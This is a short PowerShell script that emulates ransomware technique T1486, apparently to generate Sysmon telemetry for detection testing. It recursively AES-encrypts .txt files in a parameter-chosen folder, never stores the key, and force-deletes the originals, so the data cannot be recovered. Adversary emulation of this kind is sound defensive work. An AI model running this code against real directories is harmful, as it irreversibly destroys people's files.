# T1486 - Data Encrypted for Impact (Simulation)
# This script mimics ransomware by encrypting files in a target directory with AES
# and deleting the originals to generate Sysmon telemetry.

param (
    [string]$TargetFolder = "C:\DummyData"
)

Write-Host "[*] Starting T1486 Encryption Simulation on: $TargetFolder" -ForegroundColor Cyan

# 1. Generate a random AES key and IV (simulating the ransomware's cryptographic setup)
$aes = [System.Security.Cryptography.Aes]::Create()
$aes.GenerateKey()
$aes.GenerateIV()

# 2. Locate all the dummy .txt files we generated earlier
$files = Get-ChildItem -Path $TargetFolder -Filter "*.txt" -Recurse

if ($files.Count -eq 0) {
    Write-Host "[!] No files found to encrypt. Did you run the Python data generator?" -ForegroundColor Yellow
    exit
}

# 3. Iterate through files, encrypt, and delete the original
foreach ($file in $files) {
    $outPath = $file.FullName + ".encrypted"
    
    try {
        $encryptor = $aes.CreateEncryptor()
        $inStream = [System.IO.File]::OpenRead($file.FullName)
        $outStream = [System.IO.File]::Create($outPath)
        $cryptoStream = New-Object System.Security.Cryptography.CryptoStream($outStream, $encryptor, [System.Security.Cryptography.CryptoStreamMode]::Write)
        
        $inStream.CopyTo($cryptoStream)
        
        $cryptoStream.Close()
        $outStream.Close()
        $inStream.Close()
        
        # Delete original to trigger FileDelete/FileModification logs
        Remove-Item -Path $file.FullName -Force
        Write-Host "[+] Encrypted and removed: $($file.Name)" -ForegroundColor Green
    }
    catch {
        Write-Host "[-] Failed to encrypt: $($file.Name)" -ForegroundColor Red
    }
}

Write-Host "[*] Simulation Complete. Total files encrypted: $($files.Count)" -ForegroundColor Cyan